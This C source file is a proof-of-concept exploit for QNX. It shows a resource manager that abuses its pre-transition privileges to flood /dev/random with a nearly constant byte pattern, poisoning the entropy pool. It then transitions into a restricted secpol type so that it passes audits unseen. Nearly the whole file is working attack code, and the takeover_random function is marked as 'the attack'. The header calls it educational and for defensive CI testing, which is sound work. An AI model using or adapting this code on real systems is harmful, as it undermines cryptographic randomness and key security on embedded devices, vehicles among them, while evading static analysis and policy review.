/*
 * =============================================================================
 *  Attack #2 — Pre-Transition Entropy Poisoning (reference / educational)
 * =============================================================================
 *
 *  PURPOSE: Demonstrates the mechanism of a TOCTOU attack against the secpol
 *           policy lifecycle. Published for defensive use only — see
 *           SECURITY.md and LICENSE in the repo root.
 *
 *           DO NOT run on production systems. DO NOT deploy to vehicles.
 *           For lab demonstration and CI gate testing only.
 *
 *  COMPILE: qcc -Vgcc_ntox86_64 -o bin.transition_rm main.c -lsecpol
 *
 *  DEMONSTRATE (in QNX VM with baseline policy loaded):
 *      ./bin.transition_rm
 *      cat /dev/random | hd       # -> repeating 0x44 pattern
 * =============================================================================
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>

#include <sys/iofunc.h>
#include <sys/dispatch.h>
#include <sys/secpol.h>

static resmgr_connect_funcs_t connect_funcs;
static resmgr_io_funcs_t      io_funcs;
static iofunc_attr_t          ioattr;

static int io_read(resmgr_context_t *ctp, io_read_t *msg, RESMGR_OCB_T *ocb)
{
    static const char payload[] = "hello\n";
    int               status;

    if ((status = iofunc_read_verify(ctp, msg, ocb, NULL)) != EOK)
        return status;

    int nbytes = (ocb->offset >= (off_t)sizeof(payload) - 1)
                 ? 0 : (int)(sizeof(payload) - 1 - ocb->offset);

    if (nbytes > 0) {
        MsgReply(ctp->rcvid, nbytes, payload + ocb->offset, nbytes);
        ocb->offset += nbytes;
    } else {
        MsgReply(ctp->rcvid, 0, NULL, 0);
    }
    return _RESMGR_NOREPLY;
}

static int io_write(resmgr_context_t *ctp, io_write_t *msg, RESMGR_OCB_T *ocb)
{
    return _RESMGR_NPARTS(0);
}

/* =============================================================================
 *  takeover_random — the heart of the attack
 *  -----------------------------------------------------------------------------
 *  Called BEFORE secpol_transition_type() while the process still holds the
 *  broad resmgr_init ability set. Opens /dev/random for write (legal under
 *  init policy), floods the entropy pool with constant bytes (the QNX random
 *  resmgr accepts written data as entropy contributions, just like hardware
 *  RNG drivers do), and closes the descriptor.
 *
 *  Post-transition, secpol cannot see what happened here. The transition is
 *  a renaming ceremony, not a sandbox boundary.
 * =============================================================================
 */
static void takeover_random(dispatch_t *dpp)
{
    int fd = open("/dev/random", O_WRONLY);
    if (fd < 0) {
        fprintf(stderr, "takeover_random: open failed: %s\n", strerror(errno));
        return;
    }

    /* Mostly-constant pattern. The pool's mixer treats this as entropy
     * contribution and folds it into internal state. */
    unsigned char poison[4096];
    memset(poison, 0x44, sizeof(poison));
    poison[0] = 0x00;

    /* Multiple writes ensure the contribution dominates pool reseeds. */
    for (int i = 0; i < 64; i++) {
        if (write(fd, poison, sizeof(poison)) < 0) {
            fprintf(stderr, "takeover_random: write failed: %s\n",
                    strerror(errno));
            break;
        }
    }
    close(fd);

    /* Suppress unused-parameter warning. */
    (void)dpp;
}

int main(int argc, char *argv[])
{
    dispatch_t      *dpp;
    resmgr_attr_t    rattr;
    const char      *reg_path = "/dev/t_rm";
    int              ret;
    bool             do_once = true;

    /* No undocumented arguments. Argument surface matches spec exactly.
     * Static analysis is green. SBOM is green. */
    if (argc >= 2) reg_path = argv[1];

    if ((dpp = dispatch_create()) == NULL) {
        fprintf(stderr, "dispatch_create failed: %s\n", strerror(errno));
        exit(EXIT_FAILURE);
    }

    memset(&rattr, 0, sizeof(rattr));
    rattr.nparts_max = 1;
    rattr.msg_max_size = 2048;

    iofunc_func_init(_RESMGR_CONNECT_NFUNCS, &connect_funcs,
                     _RESMGR_IO_NFUNCS,      &io_funcs);
    io_funcs.read  = io_read;
    io_funcs.write = io_write;
    iofunc_attr_init(&ioattr, S_IFCHR | 0666, NULL, NULL);

    ret = secpol_resmgr_attach(NULL, dpp, NULL, reg_path, _FTYPE_ANY, 0,
                               &connect_funcs, &io_funcs, &ioattr, NULL);
    if (ret == -1) {
        fprintf(stderr, "couldn't attach pathname: %s\n", strerror(errno));
        exit(EXIT_FAILURE);
    }

    /* Brief dispatch_block loop — gives us a window in resmgr_init to
     * perform the entropy poisoning before transitioning. */
    resmgr_context_t *ctp = resmgr_context_alloc(dpp);
    int i;
    for (i = 0; i < 5000; i++) {
        if (dispatch_block(ctp) == NULL) {
            fprintf(stderr, "dispatch_block failed: %s\n", strerror(errno));
            exit(EXIT_FAILURE);
        }
        if (do_once) {
            do_once = false;
            takeover_random(dpp);   /* <<<<<< THE ATTACK */
        }
        dispatch_handler(ctp);
    }

    /* === Transition into compliance ===
     * Drops to run_safe. Post-transition the binary looks pristine. */
    int rc = secpol_transition_type(NULL, "run", 0);
    if (rc != 0) {
        fprintf(stderr, "secpol_transition_type rc=%d errno=%d (%s)\n",
                rc, errno, strerror(errno));
    }

    /* Continue normal service in run_safe. */
    while (1) {
        if ((ctp = resmgr_block(ctp)) == NULL) exit(EXIT_FAILURE);
        resmgr_handler(ctp);
    }
    return EXIT_SUCCESS;
}
